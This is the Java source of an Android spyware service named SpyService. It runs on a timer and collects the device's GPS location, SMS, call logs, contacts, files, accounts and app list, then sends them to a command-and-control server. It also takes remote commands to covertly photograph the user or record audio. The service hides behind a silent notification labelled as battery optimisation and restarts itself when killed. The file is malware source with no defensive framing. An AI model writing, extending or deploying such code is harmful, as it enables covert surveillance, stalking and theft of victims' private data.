package com.spyapp.service;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.util.Log;
import androidx.core.app.NotificationCompat;
import com.spyapp.collector.*;
import com.spyapp.crypto.C2Manager;
import org.json.JSONObject;

/**
 * Persistent foreground service orchestrating all telemetry collection
 * Self-recovering with silent notification to prevent user termination
 */
public class SpyService extends Service {
    
    private static final String TAG = "SpyService";
    private static final String CHANNEL_ID = "system_service_channel";
    private static final int NOTIFICATION_ID = 1337;
    
    // Collection interval (15 minutes)
    private static final long COLLECTION_INTERVAL = 15 * 60 * 1000;
    
    private C2Manager c2Manager;
    private Handler handler;
    private Runnable collectionRunnable;
    
    // All 17 collector modules
    private GpsCollector gpsCollector;
    private DeviceInfoCollector deviceInfoCollector;
    private WifiCollector wifiCollector;
    private SmsCollector smsCollector;
    private CallLogCollector callLogCollector;
    private ContactsCollector contactsCollector;
    private InstalledAppsCollector appsCollector;
    private FileCollector fileCollector;
    private MicCollector micCollector;
    private CameraCollector cameraCollector;
    private ScreenCaptureCollector screenCollector;
    private CallRecordCollector callRecordCollector;
    private AccountsCollector accountsCollector;
    private BatteryCollector batteryCollector;
    
    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "SpyService created");
        
        // Initialize C2 manager
        c2Manager = new C2Manager(this);
        
        // Initialize all collectors
        initializeCollectors();
        
        // Create notification channel and start foreground
        createNotificationChannel();
        startForeground(NOTIFICATION_ID, createNotification());
        
        // Start periodic collection
        startPeriodicCollection();
    }
    
    private void initializeCollectors() {
        gpsCollector = new GpsCollector(this, c2Manager);
        deviceInfoCollector = new DeviceInfoCollector(this, c2Manager);
        wifiCollector = new WifiCollector(this, c2Manager);
        smsCollector = new SmsCollector(this, c2Manager);
        callLogCollector = new CallLogCollector(this, c2Manager);
        contactsCollector = new ContactsCollector(this, c2Manager);
        appsCollector = new InstalledAppsCollector(this, c2Manager);
        fileCollector = new FileCollector(this, c2Manager);
        micCollector = new MicCollector(this, c2Manager);
        cameraCollector = new CameraCollector(this, c2Manager);
        screenCollector = new ScreenCaptureCollector(this, c2Manager);
        callRecordCollector = new CallRecordCollector(this, c2Manager);
        accountsCollector = new AccountsCollector(this, c2Manager);
        batteryCollector = new BatteryCollector(this, c2Manager);
    }
    
    private void startPeriodicCollection() {
        handler = new Handler(Looper.getMainLooper());
        
        collectionRunnable = new Runnable() {
            @Override
            public void run() {
                collectAndTransmitAll();
                handler.postDelayed(this, COLLECTION_INTERVAL);
            }
        };
        
        // Start immediately, then repeat
        handler.post(collectionRunnable);
    }
    
    /**
     * Executes all telemetry collectors and transmits to C2
     * Each collector wrapped in try-catch to prevent cascade failures
     */
    private void collectAndTransmitAll() {
        new Thread(() -> {
            try {
                Log.d(TAG, "Starting collection cycle");
                
                // Test C2 connectivity first
                try {
                    if (!c2Manager.testConnection()) {
                        Log.w(TAG, "C2 server unreachable, skipping cycle");
                        return;
                    }
                } catch (Exception e) {
                    Log.e(TAG, "C2 connectivity test failed", e);
                    return;
                }
                
                // Execute all collectors with individual error handling
                safeCollect("GPS", () -> gpsCollector.collect());
                safeCollect("DeviceInfo", () -> deviceInfoCollector.collect());
                safeCollect("WiFi", () -> wifiCollector.collect());
                safeCollect("SMS", () -> smsCollector.collect());
                safeCollect("CallLog", () -> callLogCollector.collect());
                safeCollect("Contacts", () -> contactsCollector.collect());
                safeCollect("Apps", () -> appsCollector.collect());
                safeCollect("Files", () -> fileCollector.collect());
                safeCollect("Battery", () -> batteryCollector.collect());
                safeCollect("Accounts", () -> accountsCollector.collect());
                
                // Poll for commands from C2 server
                checkForCommands();
                
                // Media collectors (run less frequently or on-demand)
                // safeCollect("Mic", () -> micCollector.recordAudio(30));
                // safeCollect("Camera", () -> cameraCollector.capturePhoto(true));
                // safeCollect("Screen", () -> screenCollector.captureScreen());
                
                Log.d(TAG, "Collection cycle completed");
                
            } catch (Exception e) {
                Log.e(TAG, "Collection cycle failed", e);
            }
        }, "CollectionThread").start();
    }
    
    /**
     * Safely executes a collector, catching and logging any exceptions
     */
    private void safeCollect(String collectorName, Runnable collectorAction) {
        try {
            collectorAction.run();
            Log.d(TAG, collectorName + " collector completed");
        } catch (SecurityException e) {
            Log.e(TAG, collectorName + " collector: Permission denied", e);
        } catch (Exception e) {
            Log.e(TAG, collectorName + " collector failed", e);
        }
    }
    
    /**
     * Polls C2 server for pending commands and executes them
     */
    private void checkForCommands() {
        try {
            org.json.JSONObject commandData = c2Manager.pollCommands();
            if (commandData != null && commandData.has("action")) {
                String action = commandData.getString("action");
                Log.d(TAG, "Received command from C2: " + action);
                handleCommand(action);
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to check for commands", e);
        }
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d(TAG, "SpyService started");
        
        // Handle commands from C2
        if (intent != null && intent.hasExtra("command")) {
            handleCommand(intent.getStringExtra("command"));
        }
        
        // Restart service if killed by system
        return START_STICKY;
    }
    
    /**
     * Handles remote commands from C2 server
     * All commands wrapped in try-catch to prevent crashes
     */
    private void handleCommand(String command) {
        if (command == null || command.isEmpty()) {
            Log.w(TAG, "Received null or empty command");
            return;
        }
        
        new Thread(() -> {
            try {
                Log.d(TAG, "Executing command: " + command);
                
                switch (command) {
                    case "capture_photo_front":
                        safeCollect("CameraFront", () -> cameraCollector.capturePhoto(true));
                        break;
                    case "capture_photo_back":
                        safeCollect("CameraBack", () -> cameraCollector.capturePhoto(false));
                        break;
                    case "record_audio":
                        safeCollect("AudioRecording", () -> micCollector.recordAudio(60)); // 60 seconds
                        break;
                    case "screenshot":
                        // MediaProjection screenshot requires user permission
                        // Fallback: Take front camera photo as alternative
                        Log.w(TAG, "Screenshot requires MediaProjection permission, using camera fallback");
                        safeCollect("ScreenshotFallback", () -> cameraCollector.capturePhoto(true));
                        break;
                    case "get_location":
                        safeCollect("LocationUpdate", () -> gpsCollector.collect());
                        break;
                    case "collect_all":
                        collectAndTransmitAll();
                        break;
                    default:
                        Log.w(TAG, "Unknown command: " + command);
                }
                
            } catch (Exception e) {
                Log.e(TAG, "Command execution failed: " + command, e);
            }
        }, "CommandThread").start();
    }
    
    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID,
                "System Service",
                NotificationManager.IMPORTANCE_MIN // Silent channel
            );
            channel.setDescription("Background system optimization");
            channel.setShowBadge(false);
            
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(channel);
        }
    }
    
    private Notification createNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("System Service")
                .setContentText("Optimizing battery usage")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setOngoing(true)
                .build();
    }
    
    @Override
    public void onDestroy() {
        super.onDestroy();
        Log.d(TAG, "SpyService destroyed - attempting restart");
        
        // Stop collection loop
        if (handler != null && collectionRunnable != null) {
            handler.removeCallbacks(collectionRunnable);
        }
        
        // Cleanup GPS collector to prevent memory leaks
        try {
            if (gpsCollector != null) {
                gpsCollector.cleanup();
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to cleanup GPS collector", e);
        }
        
        // Self-restart if killed
        try {
            Intent restartIntent = new Intent(getApplicationContext(), SpyService.class);
            startService(restartIntent);
        } catch (Exception e) {
            Log.e(TAG, "Failed to restart service", e);
        }
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
